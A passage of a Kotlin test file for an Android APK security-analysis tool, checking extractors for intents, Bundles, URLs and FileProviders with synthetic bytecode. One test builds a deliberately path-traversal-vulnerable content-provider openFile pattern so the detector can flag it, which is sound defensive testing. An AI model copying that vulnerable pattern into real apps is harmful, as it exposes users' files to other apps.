        )

        assertThat(objs[8]?.get(2)).containsExactly(1, 3)
        assertThat(objs[8]?.get(7)).containsExactly(-8)
    }

    @Test
    fun `OrderedBroadcastExtractor scopes Bundle keys strictly to result-extras Bundles`() {
        val bundleInit = ImmutableMethodReference("Landroid/os/Bundle;", "<init>", emptyList(), "V")
        val bundlePutStr = ImmutableMethodReference(
            "Landroid/os/Bundle;", "putString", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "V"
        )
        val bundlePutAll = ImmutableMethodReference(
            "Landroid/os/Bundle;", "putAll", listOf("Landroid/os/Bundle;"), "V"
        )
        val getResultExtras = ImmutableMethodReference(
            "Landroid/content/BroadcastReceiver;", "getResultExtras", listOf("Z"), "Landroid/os/Bundle;"
        )
        val setResultExtras = ImmutableMethodReference(
            "Landroid/content/BroadcastReceiver;", "setResultExtras", listOf("Landroid/os/Bundle;"), "V"
        )

        val instructions = listOf(
            // Unrelated Bundle (v0): must NOT leak "unrelated_key"
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/os/Bundle;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, bundleInit),
            ImmutableInstruction21c(Opcode.CONST_STRING, 5, ImmutableStringReference("unrelated_key")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 6, ImmutableStringReference("v")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 0, 5, 6, 0, 0, bundlePutStr),

            // Temp Bundle (v1) copied via putAll into result Bundle (v2): MUST collect "copied_key"
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Landroid/os/Bundle;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, bundleInit),
            ImmutableInstruction21c(Opcode.CONST_STRING, 5, ImmutableStringReference("copied_key")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 1, 5, 6, 0, 0, bundlePutStr),

            // Result Bundle (v2) passed to setResultExtras(v2): MUST collect "direct_key"
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Landroid/os/Bundle;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 2, 0, 0, 0, 0, bundleInit),
            ImmutableInstruction21c(Opcode.CONST_STRING, 5, ImmutableStringReference("direct_key")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 2, 5, 6, 0, 0, bundlePutStr),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 1, 0, 0, 0, bundlePutAll),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 7, 2, 0, 0, 0, setResultExtras),

            // Mutated getResultExtras(true) Bundle (v3): MUST collect "mutated_key"
            ImmutableInstruction11n(Opcode.CONST_4, 4, 1),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 7, 4, 0, 0, 0, getResultExtras),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
            ImmutableInstruction21c(Opcode.CONST_STRING, 5, ImmutableStringReference("mutated_key")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 3, 5, 6, 0, 0, bundlePutStr),

            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val cfg = MethodCFG(instructions)
        val extractor = OrderedBroadcastExtractor(testEngine())
        val keys = extractor.extractResultBundleKeys(instructions, cfg, cfg.computeStringRegisters())
        assertThat(keys).containsExactly("copied_key", "direct_key", "mutated_key")
    }

    @Test
    fun `UriPatternExtractor findQueryParamMapIds distinguishes query-param Maps from unrelated Maps`() {
        val getNames = ImmutableMethodReference("Landroid/net/Uri;", "getQueryParameterNames", emptyList(), "Ljava/util/Set;")
        val setIter = ImmutableMethodReference("Ljava/util/Set;", "iterator", emptyList(), "Ljava/util/Iterator;")
        val iterNext = ImmutableMethodReference("Ljava/util/Iterator;", "next", emptyList(), "Ljava/lang/Object;")
        val getParam = ImmutableMethodReference("Landroid/net/Uri;", "getQueryParameter", listOf("Ljava/lang/String;"), "Ljava/lang/String;")
        val mapInit = ImmutableMethodReference("Ljava/util/HashMap;", "<init>", emptyList(), "V")
        val mapPut = ImmutableMethodReference("Ljava/util/Map;", "put", listOf("Ljava/lang/Object;", "Ljava/lang/Object;"), "Ljava/lang/Object;")
        val unmodMap = ImmutableMethodReference("Ljava/util/Collections;", "unmodifiableMap", listOf("Ljava/util/Map;"), "Ljava/util/Map;")

        val instructions = listOf(
            // Unrelated Map in v0 (ID = 0)
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/util/HashMap;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, mapInit),
            ImmutableInstruction21c(Opcode.CONST_STRING, 6, ImmutableStringReference("cfg_key")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 7, ImmutableStringReference("cfg_val")),
            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 3, 0, 6, 7, 0, 0, mapPut),

            // Query-param Map in v1 (ID = 5)
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/util/HashMap;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, mapInit),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 8, 0, 0, 0, 0, getNames),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 1, 2, 0, 0, 0, 0, setIter),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 1, 2, 0, 0, 0, 0, iterNext),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
            ImmutableInstruction21c(Opcode.CHECK_CAST, 3, ImmutableTypeReference("Ljava/lang/String;")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 8, 3, 0, 0, 0, getParam),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 4),
            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 3, 1, 3, 4, 0, 0, mapPut),
            // Wrapped via Collections.unmodifiableMap(v1) -> v5 aliases ID 5
            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 1, 0, 0, 0, 0, unmodMap),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 5),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val cfg = MethodCFG(instructions)
        val extractor = UriPatternExtractor(
            ManifestAnalysis("com.example", emptyList(), emptyList(), emptyList(), emptyList(), emptyList()),
            testEngine()
        )
        val (regObjectsAt, paramMapIds) = extractor.findQueryParamMapIds(instructions, cfg)

        assertThat(paramMapIds).containsExactly(5)
        assertThat(regObjectsAt[19]?.get(5)).containsExactly(5)
        assertThat(regObjectsAt[19]?.get(0)).containsExactly(0)
    }

    @Test
    fun `FileProviderExtractor skips unlinked XML scan once all manifest authorities are resolved`() {
        val stream = javaClass.getResourceAsStream("/testapp.apk")
            ?: error("testapp.apk missing from test resources")
        val testApk = File.createTempFile("fp-src", ".apk")
        testApk.deleteOnExit()
        stream.use { input -> testApk.outputStream().use { input.copyTo(it) } }

        val (manifestXmlBytes, pathsXmlBytes) = java.util.zip.ZipFile(testApk).use { zf ->
            val m = zf.getInputStream(zf.getEntry("AndroidManifest.xml")).use { it.readBytes() }
            val p = zf.getInputStream(zf.getEntry("res/xml/file_paths.xml")).use { it.readBytes() }
            m to p
        }

        val synthApk = File.createTempFile("fp-synth", ".apk")
        synthApk.deleteOnExit()
        java.util.zip.ZipOutputStream(synthApk.outputStream()).use { zos ->
            zos.putNextEntry(java.util.zip.ZipEntry("res/xml/resolved_empty.xml"))
            zos.write(manifestXmlBytes)
            zos.closeEntry()
            zos.putNextEntry(java.util.zip.ZipEntry("res/xml/unreferenced_paths.xml"))
            zos.write(pathsXmlBytes)
            zos.closeEntry()
        }

        val manifest = ManifestAnalysis(
            packageName = "com.example.fp",
            activities = emptyList(),
            services = emptyList(),
            receivers = emptyList(),
            providers = listOf(
                ProviderComponent(
                    name = "androidx.core.content.FileProvider",
                    authority = "com.example.fp.provider",
                    isExported = false,
                    readPermission = null,
                    writePermission = null,
                    permission = null,
                    grantUriPermissions = true,
                    pathPermissions = emptyList()
                )
            ),
            customPermissions = emptyList()
        )
        val emptyArsc = ArscParser.ArscData(emptyMap(), emptyMap())

        // Case 1: Manifest metadata resolved the sole FileProvider authority -> unreferenced XML must NOT be scanned
        val resolvedManifest = BinaryManifestParser.ParseResult(
            filters = emptyMap(),
            aliasTargets = emptyMap(),
            providerFilePaths = listOf(
                BinaryManifestParser.ProviderFilePathsRef(
                    providerName = "androidx.core.content.FileProvider",
                    authorities = listOf("com.example.fp.provider"),
                    resourceRef = "@0x7f010001",
                    resolvedZipPath = "res/xml/resolved_empty.xml"
                )
            )
        )
        val resolvedExtractor = FileProviderExtractor(manifest, testEngine())
        resolvedExtractor.processApkResources(listOf(synthApk.absolutePath), emptyArsc, resolvedManifest)
        assertThat(resolvedExtractor.getResults()).isEmpty()

        // Case 2: Manifest metadata missing -> fallback scans unreferenced XML for the unresolved authority
        val unresolvedManifest = BinaryManifestParser.ParseResult(
            filters = emptyMap(),
            aliasTargets = emptyMap(),
            providerFilePaths = emptyList()
        )
        val fallbackExtractor = FileProviderExtractor(manifest, testEngine())
        fallbackExtractor.processApkResources(listOf(synthApk.absolutePath), emptyArsc, unresolvedManifest)
        assertThat(fallbackExtractor.getResults()).isNotEmpty()
        assertThat(fallbackExtractor.getResults().all { it.authority == "com.example.fp.provider" }).isTrue()
    }

    @Test
    fun `IntentExtraExtractor computeIntentTargets preserves diamond actions and links putExtra before setClass`() {
        val intentInit = ImmutableMethodReference("Landroid/content/Intent;", "<init>", emptyList(), "V")
        val putExtra = ImmutableMethodReference(
            "Landroid/content/Intent;", "putExtra", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Landroid/content/Intent;"
        )
        val setAction = ImmutableMethodReference(
            "Landroid/content/Intent;", "setAction", listOf("Ljava/lang/String;"), "Landroid/content/Intent;"
        )
        val setClass = ImmutableMethodReference(
            "Landroid/content/Intent;", "setClass", listOf("Landroid/content/Context;", "Ljava/lang/Class;"), "Landroid/content/Intent;"
        )

        val instructions = listOf(
            // idx 0 (addr 0, 2u): new-instance v0, Intent
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
            // idx 1 (addr 2, 3u): invoke-direct {v0}, Intent.<init>()V
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, intentInit),
            // idx 2 (addr 5, 2u): const-string v2, "k"
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("k")),
            // idx 3 (addr 7, 3u): putExtra BEFORE setAction / setClass
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 0, 2, 2, 0, 0, putExtra),
            // idx 4 (addr 10, 2u): if-eqz v5, +8 -> addr 18 (idx 8)
            ImmutableInstruction21t(Opcode.IF_EQZ, 5, 8),
            // idx 5 (addr 12, 2u): const-string v3, "ACTION_A"
            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("ACTION_A")),
            // idx 6 (addr 14, 3u): invoke-virtual {v0, v3}, setAction
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 3, 0, 0, 0, setAction),
            // idx 7 (addr 17, 1u): goto +6 -> addr 23 (idx 10)
            ImmutableInstruction10t(Opcode.GOTO, 6),
            // idx 8 (addr 18, 2u): const-string v3, "ACTION_B"
            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("ACTION_B")),
            // idx 9 (addr 20, 3u): invoke-virtual {v0, v3}, setAction
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 3, 0, 0, 0, setAction),
            // idx 10 (addr 23, 2u): const-class v4, Lpkg/DestActivity;
            ImmutableInstruction21c(Opcode.CONST_CLASS, 4, ImmutableTypeReference("Lpkg/DestActivity;")),
            // idx 11 (addr 25, 3u): invoke-virtual {v0, v6, v4}, setClass
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 0, 6, 4, 0, 0, setClass),
            // idx 12 (addr 28, 1u): return-void
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val cfg = MethodCFG(instructions)
        val extractor = IntentExtraExtractor(testEngine(), emptySet())
        val targets = extractor.computeIntentTargets(
            instructions, cfg, cfg.computeStringRegisters(), cfg.computeClassRegisters()
        )

        assertThat(targets[3]?.get(0)).containsExactly(
            IntentExtraExtractor.IntentTargetInfo("Lpkg/DestActivity;", "ACTION_A"),
            IntentExtraExtractor.IntentTargetInfo("Lpkg/DestActivity;", "ACTION_B")
        )
    }

    @Test
    fun `FileProviderExtractor assembleStringBuilder tracks fluent append aliases and rejects conflicting branches`() {
        val sbInit = ImmutableMethodReference("Ljava/lang/StringBuilder;", "<init>", emptyList(), "V")
        val sbAppend = ImmutableMethodReference(
            "Ljava/lang/StringBuilder;", "append", listOf("Ljava/lang/String;"), "Ljava/lang/StringBuilder;"
        )
        val sbToString = ImmutableMethodReference("Ljava/lang/StringBuilder;", "toString", emptyList(), "Ljava/lang/String;")
        val getPkg = ImmutableMethodReference("Landroid/content/Context;", "getPackageName", emptyList(), "Ljava/lang/String;")

        val extractor = FileProviderExtractor(
            ManifestAnalysis("com.example.app", emptyList(), emptyList(), emptyList(), emptyList(), emptyList()),
            testEngine()
        )

        // Case A: fluent append() returns reassigned across v0 -> v1 -> v2
        val fluentInstrs = listOf(
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/lang/StringBuilder;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, sbInit),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 5, 0, 0, 0, 0, getPkg),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 3, 0, 0, 0, sbAppend),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference(".fileprovider")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 4, 0, 0, 0, sbAppend),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, sbToString),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val fluentCfg = MethodCFG(fluentInstrs)
        assertThat(
            extractor.assembleStringBuilder(fluentInstrs, fluentCfg, fluentCfg.computeStringRegisters(), 9, 2, "com.example.app")
        ).isEqualTo("com.example.app.fileprovider")

        // Case B: mutually exclusive branches append different suffixes -> must return null, never ".debug.release"
        val branchInstrs = listOf(
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/lang/StringBuilder;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, sbInit),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 5, 0, 0, 0, 0, getPkg),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 3, 0, 0, 0, sbAppend),
            ImmutableInstruction21t(Opcode.IF_EQZ, 6, 8),
            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference(".debug")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 4, 0, 0, 0, sbAppend),
            ImmutableInstruction10t(Opcode.GOTO, 6),
            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference(".release")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 4, 0, 0, 0, sbAppend),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, sbToString),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val branchCfg = MethodCFG(branchInstrs)
        assertThat(
            extractor.assembleStringBuilder(branchInstrs, branchCfg, branchCfg.computeStringRegisters(), 11, 0, "com.example.app")
        ).isNull()
    }

    @Test
    fun `DexUtils extractStringArray follows move-object aliases and orders by array slot index`() {
        val instructions = listOf(
            ImmutableInstruction11n(Opcode.CONST_4, 5, 2),
            ImmutableInstruction22c(Opcode.NEW_ARRAY, 0, 5, ImmutableTypeReference("[Ljava/lang/String;")),
            ImmutableInstruction12x(Opcode.MOVE_OBJECT, 1, 0),
            // Write slot 1 first via alias v1
            ImmutableInstruction11n(Opcode.CONST_4, 2, 1),
            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("second")),
            ImmutableInstruction23x(Opcode.APUT_OBJECT, 3, 1, 2),
            // Write slot 0 second via original v0
            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("first")),
            ImmutableInstruction23x(Opcode.APUT_OBJECT, 3, 0, 2),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val cfg = MethodCFG(instructions)
        val elems = DexUtils.extractStringArray(instructions, cfg, cfg.computeStringRegisters(), 9, 1)
        assertThat(elems).containsExactly("first", "second").inOrder()
    }

    @Test
    fun `SecurityPatternDetector propagates taint across 6-argument invoke-range calls`() {
        val getLastSeg = ImmutableMethodReference(
            "Landroid/net/Uri;", "getLastPathSegment", emptyList(), "Ljava/lang/String;"
        )
        val stringsKtCall = ImmutableMethodReference(
            "Lkotlin/text/StringsKt;",
            "replace\$default",
            listOf("Ljava/lang/String;", "Ljava/lang/String;", "Ljava/lang/String;", "Z", "I", "Ljava/lang/Object;"),
            "Ljava/lang/String;"
        )
        val fileInit = ImmutableMethodReference("Ljava/io/File;", "<init>", listOf("Ljava/lang/String;"), "V")
        val fisInit = ImmutableMethodReference("Ljava/io/FileInputStream;", "<init>", listOf("Ljava/io/File;"), "V")

        val instructions = listOf(
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 8, 0, 0, 0, 0, getLastSeg),
            // Tainted value placed in v5 = 6th argument slot (index 5) of invoke-static/range {v0..v5}
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 5),
            ImmutableInstruction3rc(Opcode.INVOKE_STATIC_RANGE, 0, 6, stringsKtCall),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 6),
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 7, ImmutableTypeReference("Ljava/io/File;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 7, 6, 0, 0, 0, fileInit),
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 9, ImmutableTypeReference("Ljava/io/FileInputStream;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 9, 7, 0, 0, 0, fisInit),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val detector = SecurityPatternDetector(testEngine())
        detector.processMethod("Lcom/example/Prov;", "openFile", instructions, isProvider = true)
        assertThat(detector.getResults().map { it.category }).containsExactly("PATH_TRAVERSAL_OPEN")
    }

    @Test
    fun `UrlExtractor processOkHttpUrlBuilder preserves diamond hosts and common conflicted path prefix`() {
        val initRef = ImmutableMethodReference("Lokhttp3/HttpUrl\$Builder;", "<init>", emptyList(), "V")
        val schemeRef = ImmutableMethodReference(
            "Lokhttp3/HttpUrl\$Builder;", "scheme", listOf("Ljava/lang/String;"), "Lokhttp3/HttpUrl\$Builder;"
        )
        val hostRef = ImmutableMethodReference(
            "Lokhttp3/HttpUrl\$Builder;", "host", listOf("Ljava/lang/String;"), "Lokhttp3/HttpUrl\$Builder;"
        )
        val segRef = ImmutableMethodReference(
            "Lokhttp3/HttpUrl\$Builder;", "addPathSegment", listOf("Ljava/lang/String;"), "Lokhttp3/HttpUrl\$Builder;"
        )
        val buildRef = ImmutableMethodReference("Lokhttp3/HttpUrl\$Builder;", "build", emptyList(), "Lokhttp3/HttpUrl;")

        val instructions = listOf(
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lokhttp3/HttpUrl\$Builder;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, initRef),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("https")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, schemeRef),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("v1")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, segRef),
            ImmutableInstruction21t(Opcode.IF_EQZ, 5, 13),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("alpha.example.com")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, hostRef),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("users")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, segRef),
            ImmutableInstruction10t(Opcode.GOTO, 11),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("beta.example.com")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, hostRef),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("orders")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, segRef),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, buildRef),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val cfg = MethodCFG(instructions)
        val extractor = UrlExtractor(testEngine())
        extractor.processOkHttpUrlBuilder(
            instructions, cfg.computeFeasibleFlow(), cfg.computeStringRegisters(), cfg.computeIntRegisters(), "Lcom/example/Client;"
        )
        assertThat(extractor.getResults().map { it.fullUrl }).containsExactly(
            "https://alpha.example.com/v1/{segment}",
            "https://beta.example.com/v1/{segment}"
        )
    }

    // ==================== Wave 2 Learning Upgrades ====================

    private fun buildDexClasses(vararg classes: ClassDef): Map<String, DexBackedClassDef> {
        val opcodes = Opcodes.forDexVersion(35)
        val pool = DexPool(opcodes)
        for (cls in classes) pool.internClass(cls)
        val store = MemoryDataStore()
        pool.writeTo(store)
        val dex = DexBackedDexFile(opcodes, store.data.copyOf(store.size))
        return dex.classes.associateBy { it.type }
    }

    @Test
    fun `MethodCFG computeIntRegisters folds bitwise OR AND XOR constants`() {
        val instructions = listOf(
            // v0 = 0x08000000 (FLAG_UPDATE_CURRENT), v1 = 0x04000000 (FLAG_IMMUTABLE)
            ImmutableInstruction31i(Opcode.CONST, 0, 0x08000000),
            ImmutableInstruction31i(Opcode.CONST, 1, 0x04000000),
            // v2 = v0 | v1 = 0x0c000000
            ImmutableInstruction23x(Opcode.OR_INT, 2, 0, 1),
            // v3 = 0x02000000; v3 |= v0 -> 0x0a000000
            ImmutableInstruction31i(Opcode.CONST, 3, 0x02000000),
            ImmutableInstruction12x(Opcode.OR_INT_2ADDR, 3, 0),
            // v4 = 0x10; v4 = v4 | 0x200 (OR_INT_LIT16) -> 0x210
            ImmutableInstruction21s(Opcode.CONST_16, 4, 0x10),
            ImmutableInstruction22s(Opcode.OR_INT_LIT16, 4, 4, 0x200),
            // v5 = v4 & 0x1f (AND_INT_LIT8) -> 0x10
            ImmutableInstruction22b(Opcode.AND_INT_LIT8, 5, 4, 0x1f),
            // v6 = v5 ^ 0x05 (XOR_INT_LIT8) -> 0x15
            ImmutableInstruction22b(Opcode.XOR_INT_LIT8, 6, 5, 0x05),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val ints = MethodCFG(instructions).computeIntRegisters()
        assertThat(ints[9]).containsEntry(2, 0x0c000000)
        assertThat(ints[9]).containsEntry(3, 0x0a000000)
        assertThat(ints[9]).containsEntry(4, 0x210)
        assertThat(ints[9]).containsEntry(5, 0x10)
        assertThat(ints[9]).containsEntry(6, 0x15)
    }

    @Test
    fun `DexUtils extractObjectArrayStrings resolves positional slots from filled-new-array and new-array`() {
        // Case 1: filled-new-array {v0="alpha", v1=<dynamic>, v2="gamma"}, [Ljava/lang/Object;
        val filledInstrs = listOf(
            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("alpha")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("gamma")),
            ImmutableInstruction35c(Opcode.FILLED_NEW_ARRAY, 3, 0, 1, 2, 0, 0, ImmutableTypeReference("[Ljava/lang/Object;")),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val filledCfg = MethodCFG(filledInstrs)
        assertThat(
            DexUtils.extractObjectArrayStrings(filledInstrs, filledCfg, filledCfg.computeStringRegisters(), 4, 3)
        ).containsExactly("alpha", null, "gamma").inOrder()

        // Case 2: new-array [Ljava/lang/Object; size 3 with out-of-order aput-object and dynamic slot 1
        val newArrInstrs = listOf(
            ImmutableInstruction11n(Opcode.CONST_4, 5, 3),
            ImmutableInstruction22c(Opcode.NEW_ARRAY, 0, 5, ImmutableTypeReference("[Ljava/lang/Object;")),
            // slot 2 = "items"
            ImmutableInstruction11n(Opcode.CONST_4, 1, 2),
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("items")),
            ImmutableInstruction23x(Opcode.APUT_OBJECT, 2, 0, 1),
            // slot 1 = dynamic v6
            ImmutableInstruction11n(Opcode.CONST_4, 1, 1),
            ImmutableInstruction23x(Opcode.APUT_OBJECT, 6, 0, 1),
            // slot 0 = "v1"
            ImmutableInstruction11n(Opcode.CONST_4, 1, 0),
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("v1")),
            ImmutableInstruction23x(Opcode.APUT_OBJECT, 2, 0, 1),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val newArrCfg = MethodCFG(newArrInstrs)
        assertThat(
            DexUtils.extractObjectArrayStrings(newArrInstrs, newArrCfg, newArrCfg.computeStringRegisters(), 10, 0)
        ).containsExactly("v1", null, "items").inOrder()
    }

    @Test
    fun `DynamicReceiverExtractor resolves multi-hop compat wrappers, SDK_INT merges, and skips null receivers`() {
        val ctxReg2 = ImmutableMethodReference(
            "Landroid/content/Context;", "registerReceiver",
            listOf("Landroid/content/BroadcastReceiver;", "Landroid/content/IntentFilter;"),
            "Landroid/content/Intent;"
        )
        val ctxReg3 = ImmutableMethodReference(
            "Landroid/content/Context;", "registerReceiver",
            listOf("Landroid/content/BroadcastReceiver;", "Landroid/content/IntentFilter;", "I"),
            "Landroid/content/Intent;"
        )
        val ctxReg4 = ImmutableMethodReference(
            "Landroid/content/Context;", "registerReceiver",
            listOf("Landroid/content/BroadcastReceiver;", "Landroid/content/IntentFilter;", "Ljava/lang/String;", "Landroid/os/Handler;"),
            "Landroid/content/Intent;"
        )
        val ctxReg5 = ImmutableMethodReference(
            "Landroid/content/Context;", "registerReceiver",
            listOf("Landroid/content/BroadcastReceiver;", "Landroid/content/IntentFilter;", "Ljava/lang/String;", "Landroid/os/Handler;", "I"),
            "Landroid/content/Intent;"
        )
        val api33Ref = ImmutableMethodReference(
            "Lcompat/ZApi33Impl;", "registerReceiver",
            listOf("Landroid/content/Context;", "Landroid/content/BroadcastReceiver;", "Landroid/content/IntentFilter;", "I"),
            "Landroid/content/Intent;"
        )
        val compatRef = ImmutableMethodReference(
            "Lcompat/ACompatWrapper;", "registerReceiver",
            listOf("Landroid/content/Context;", "Landroid/content/BroadcastReceiver;", "Landroid/content/IntentFilter;", "I"),
            "Landroid/content/Intent;"
        )
        val filterInitStr = ImmutableMethodReference(
            "Landroid/content/IntentFilter;", "<init>", listOf("Ljava/lang/String;"), "V"
        )
        val filterAddAction = ImmutableMethodReference(
            "Landroid/content/IntentFilter;", "addAction", listOf("Ljava/lang/String;"), "V"
        )
        val myRecvInit = ImmutableMethodReference("Lapp/MyReceiver;", "<init>", emptyList(), "V")

        // ACompatWrapper sorts BEFORE ZApi33Impl and contains BOTH a legacy 4-arg fallback (no flags)
        // AND an API 33+ delegate to ZApi33Impl — tests monotone fixed-point wrapper convergence.
        val compatClass = ImmutableClassDef(
            "Lcompat/ACompatWrapper;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcompat/ACompatWrapper;", "registerReceiver",
                    listOf(
                        ImmutableMethodParameter("Landroid/content/Context;", null, null),
                        ImmutableMethodParameter("Landroid/content/BroadcastReceiver;", null, null),
                        ImmutableMethodParameter("Landroid/content/IntentFilter;", null, null),
                        ImmutableMethodParameter("I", null, null)
                    ),
                    "Landroid/content/Intent;", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        6, // locals v0,v1; params p0=v2(ctx), p1=v3(recv), p2=v4(filter), p3=v5(flags)
                        listOf(
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 0),
